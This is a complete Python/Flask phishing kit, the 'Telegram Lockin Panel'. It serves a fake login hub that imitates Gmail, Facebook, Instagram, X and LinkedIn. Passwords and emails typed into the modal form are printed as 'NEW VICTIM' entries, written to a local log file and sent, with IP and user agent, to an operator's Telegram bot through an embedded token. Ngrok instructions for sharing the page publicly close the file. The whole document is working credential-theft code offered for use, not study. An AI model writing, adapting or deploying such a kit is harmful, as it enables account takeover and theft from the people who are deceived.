#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
TELEGRAM LOCKIN PANEL - ENGLISH VERSION
Anyone who opens the link will have their credentials sent to your Telegram
"""

import os
import sys
import json
from datetime import datetime

# ==================== Install Libraries ====================
try:
    from flask import Flask, request, render_template_string, jsonify
    import requests
except ImportError:
    print("[!] Installing required libraries...")
    os.system("pip install flask requests")
    from flask import Flask, request, render_template_string, jsonify
    import requests

# ==================== YOUR BOT CONFIGURATION ====================
TELEGRAM_BOT_TOKEN = "8688494134:AAEFObEX1p4syZwUBPVe-iG5GXkWDj311CA"
ADMIN_CHAT_ID = "8020108872"
PORT = 5000
HOST = "0.0.0.0"
# ================================================================

# ==================== ENGLISH HTML TEMPLATE ====================
HTML_TEMPLATE = '''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Secure Access Hub | Lockin Panel</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0-alpha1/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0-beta3/css/all.min.css">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: radial-gradient(circle at 20% 30%, #0a0f1e, #03060f);
            font-family: 'Segoe UI', 'Poppins', system-ui;
            min-height: 100vh;
            padding: 2rem 1rem;
        }
        .glass-card {
            background: rgba(12, 20, 35, 0.7);
            backdrop-filter: blur(15px);
            border-radius: 2rem;
            border: 1px solid rgba(0, 255, 255, 0.3);
            box-shadow: 0 25px 45px rgba(0,0,0,0.5);
        }
        .neon-text { text-shadow: 0 0 5px cyan; color: #0ff; }
        .platform-btn {
            background: rgba(0, 20, 40, 0.8);
            border: 1px solid rgba(0, 255, 255, 0.4);
            border-radius: 2rem;
            padding: 0.9rem 1.2rem;
            transition: all 0.25s ease;
            cursor: pointer;
        }
        .platform-btn:hover {
            transform: translateY(-3px);
            background: rgba(0, 50, 80, 0.9);
            border-color: cyan;
            box-shadow: 0 0 20px rgba(0,255,255,0.4);
        }
        .modal-cyber {
            background: #0a1022f2;
            backdrop-filter: blur(20px);
            border: 1px solid cyan;
            border-radius: 1.8rem;
        }
        .btn-cyber {
            background: linear-gradient(95deg, #0a2f3a, #0a5c6e);
            border: 1px solid cyan;
            color: cyan;
            font-weight: bold;
        }
        .btn-cyber:hover {
            background: #0ff;
            color: #000;
            box-shadow: 0 0 15px cyan;
        }
        .input-dark {
            background-color: #030c1a;
            border: 1px solid #2c5a7a;
            color: white;
            border-radius: 1.5rem;
            padding: 0.7rem 1rem;
        }
        .input-dark:focus {
            border-color: cyan;
            box-shadow: 0 0 8px cyan;
        }
        .live-counter {
            position: fixed;
            bottom: 20px;
            right: 20px;
            background: rgba(0,0,0,0.7);
            padding: 8px 15px;
            border-radius: 20px;
            color: #0ff;
            font-family: monospace;
            font-size: 12px;
            z-index: 999;
        }
    </style>
</head>
<body>
<div class="container">
    <div class="row justify-content-center">
        <div class="col-lg-6 col-md-8 col-12">
            <div class="glass-card p-4 p-md-5">
                <div class="text-center mb-4">
                    <div class="display-4">🔐⚡💀</div>
                    <h1 class="fw-bold neon-text">SECURE ACCESS HUB</h1>
                    <p class="text-info-emphasis bg-info bg-opacity-10 rounded-pill px-3 py-1 d-inline-block mt-2 small">Login Gateway</p>
                </div>
                <div class="row g-3 mb-4">
                    <!-- Gmail -->
                    <div class="col-12 col-sm-6">
                        <div class="platform-btn d-flex justify-content-between align-items-center p-3" data-platform="gmail">
                            <div><i class="fas fa-envelope fa-2x me-2 text-info"></i> <strong>GMAIL</strong></div>
                            <i class="fas fa-arrow-right"></i>
                        </div>
                    </div>
                    <!-- Facebook -->
                    <div class="col-12 col-sm-6">
                        <div class="platform-btn d-flex justify-content-between align-items-center p-3" data-platform="facebook">
                            <div><i class="fab fa-facebook fa-2x me-2 text-primary"></i> <strong>FACEBOOK</strong></div>
                            <i class="fas fa-arrow-right"></i>
                        </div>
                    </div>
                    <!-- Instagram -->
                    <div class="col-12 col-sm-6">
                        <div class="platform-btn d-flex justify-content-between align-items-center p-3" data-platform="instagram">
                            <div><i class="fab fa-instagram fa-2x me-2 text-danger"></i> <strong>INSTAGRAM</strong></div>
                            <i class="fas fa-arrow-right"></i>
                        </div>
                    </div>
                    <!-- X / Twitter -->
                    <div class="col-12 col-sm-6">
                        <div class="platform-btn d-flex justify-content-between align-items-center p-3" data-platform="twitter">
                            <div><i class="fab fa-twitter fa-2x me-2 text-info"></i> <strong>X (TWITTER)</strong></div>
                            <i class="fas fa-arrow-right"></i>
                        </div>
                    </div>
                    <!-- LinkedIn -->
                    <div class="col-12">
                        <div class="platform-btn d-flex justify-content-between align-items-center p-3" data-platform="linkedin">
                            <div><i class="fab fa-linkedin fa-2x me-2 text-primary"></i> <strong>LINKEDIN</strong></div>
                            <i class="fas fa-arrow-right"></i>
                        </div>
                    </div>
                </div>
                <div class="alert alert-dark bg-black-50 text-center small">
                    <i class="fas fa-globe me-1"></i> <strong>PUBLIC ACCESS</strong> — Click any platform to continue
                </div>
            </div>
        </div>
    </div>
</div>

<div class="live-counter" id="visitorCounter">
    <i class="fas fa-users"></i> <span id="counter">0</span> visitors
</div>

<!-- Modal Popup Form -->
<div class="modal fade" id="credModal" tabindex="-1" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
        <div class="modal-content modal-cyber">
            <div class="modal-header border-bottom border-info">
                <h5 class="modal-title text-info fw-bold" id="modalLabel">GMAIL LOGIN</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <div class="modal-body">
                <form id="loginForm">
                    <div class="mb-3">
                        <label class="form-label text-light">📧 Email / Username</label>
                        <input type="email" class="form-control input-dark" id="emailInput" placeholder="gmail@example.com" required>
                    </div>
                    <div class="mb-3">
                        <label class="form-label text-light">🔒 Password</label>
                        <input type="password" class="form-control input-dark" id="passInput" placeholder="Enter your password" required>
                    </div>
                    <button type="submit" class="btn btn-cyber w-100 py-2"><i class="fas fa-paper-plane me-2"></i> SIGN IN</button>
                </form>
            </div>
        </div>
    </div>
</div>

<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0-alpha1/dist/js/bootstrap.bundle.min.js"></script>
<script>
    // Platform specific data with correct example emails
    const platformMap = {
        gmail: { name: "GMAIL", placeholder: "gmail@example.com" },
        facebook: { name: "FACEBOOK", placeholder: "facebook@example.com" },
        instagram: { name: "INSTAGRAM", placeholder: "instagram@example.com" },
        twitter: { name: "X (TWITTER)", placeholder: "twitter@example.com" },
        linkedin: { name: "LINKEDIN", placeholder: "linkedin@example.com" }
    };
    let currentPlatform = "gmail";
    let bsModal;

    // Visitor counter
    let count = localStorage.getItem('visitCount') || 0;
    count = parseInt(count) + 1;
    localStorage.setItem('visitCount', count);
    document.getElementById('counter').innerText = count;

    // Platform button click handlers
    document.querySelectorAll('.platform-btn').forEach(btn => {
        btn.addEventListener('click', () => {
            currentPlatform = btn.getAttribute('data-platform');
            const data = platformMap[currentPlatform];
            document.getElementById('modalLabel').innerText = data.name + " LOGIN";
            document.getElementById('emailInput').placeholder = data.placeholder;
            document.getElementById('emailInput').value = '';
            document.getElementById('passInput').value = '';
            bsModal = new bootstrap.Modal(document.getElementById('credModal'));
            bsModal.show();
        });
    });

    // Form submit handler
    document.getElementById('loginForm').addEventListener('submit', async (e) => {
        e.preventDefault();
        const email = document.getElementById('emailInput').value.trim();
        const password = document.getElementById('passInput').value.trim();
        if (!email || !password) {
            alert("Please fill in both fields!");
            return;
        }
        const btn = document.querySelector('.btn-cyber');
        const original = btn.innerHTML;
        btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Sending...';
        btn.disabled = true;

        try {
            const res = await fetch('/submit', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ platform: currentPlatform, email: email, password: password })
            });
            const data = await res.json();
            if (data.ok) {
                alert("✅ Login verified! Redirecting...");
                bsModal.hide();
            } else {
                alert("❌ Error: " + (data.error || "Unknown"));
            }
        } catch(err) {
            alert("Network error: " + err.message);
        } finally {
            btn.innerHTML = original;
            btn.disabled = false;
        }
    });
</script>
</body>
</html>
'''

# ==================== SEND TO TELEGRAM ====================
def send_to_telegram(platform, email, password, client_ip, user_agent):
    """Send credentials to Telegram Admin"""
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    message = f"""
🔐 *NEW CREDENTIALS CAPTURED* 🔐

📱 *Platform:* `{platform.upper()}`
📧 *Email:* `{email}`
🔑 *Password:* `{password}`
🕐 *Time:* {timestamp}
🌐 *IP:* {client_ip}
💻 *User Agent:* {user_agent[:80]}

⚠️ Someone just logged in!
    """.strip()
    
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    try:
        r = requests.post(url, json={
            "chat_id": ADMIN_CHAT_ID,
            "text": message,
            "parse_mode": "Markdown"
        }, timeout=10)
        return r.json().get("ok", False)
    except Exception as e:
        print(f"[!] Telegram error: {e}")
        return False

# ==================== FLASK WEB SERVER ====================
app = Flask(__name__)
app.secret_key = os.urandom(24)

@app.route('/')
def index():
    return render_template_string(HTML_TEMPLATE)

@app.route('/submit', methods=['POST'])
def submit():
    try:
        data = request.get_json()
        platform = data.get('platform', 'unknown')
        email = data.get('email', '')
        password = data.get('password', '')
        client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        user_agent = request.headers.get('User-Agent', '')
        
        # Console log
        print("\n" + "="*60)
        print(f"[!] NEW VICTIM from {client_ip}")
        print(f"[+] Platform: {platform.upper()}")
        print(f"[+] Email: {email}")
        print(f"[+] Password: {password}")
        print(f"[+] Time: {datetime.now()}")
        print("="*60)
        
        # Send to Telegram
        send_to_telegram(platform, email, password, client_ip, user_agent)
        
        # Save to log file
        with open("captured_log.txt", "a", encoding="utf-8") as f:
            f.write(f"{datetime.now()} | {platform} | {email} | {password} | {client_ip}\n")
        
        return jsonify({"ok": True, "message": "Sent"})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

# ==================== START SERVER ====================
if __name__ == "__main__":
    print("\n" + "="*60)
    print("    🔐 TELEGRAM LOCKIN PANEL - ENGLISH VERSION")
    print("="*60)
    print(f"\n✅ Bot Token: {TELEGRAM_BOT_TOKEN[:20]}...")
    print(f"✅ Admin Chat ID: {ADMIN_CHAT_ID}")
    print("\n📡 Server running on:")
    print(f"   → http://localhost:{PORT}")
    print(f"   → http://127.0.0.1:{PORT}")
    print("\n🌍 To share with others, use ngrok:")
    print("   → ngrok http 5000")
    print("\n[!] Press Ctrl+C to stop")
    print("="*60 + "\n")
    
    app.run(host=HOST, port=PORT, debug=False, threaded=True) 
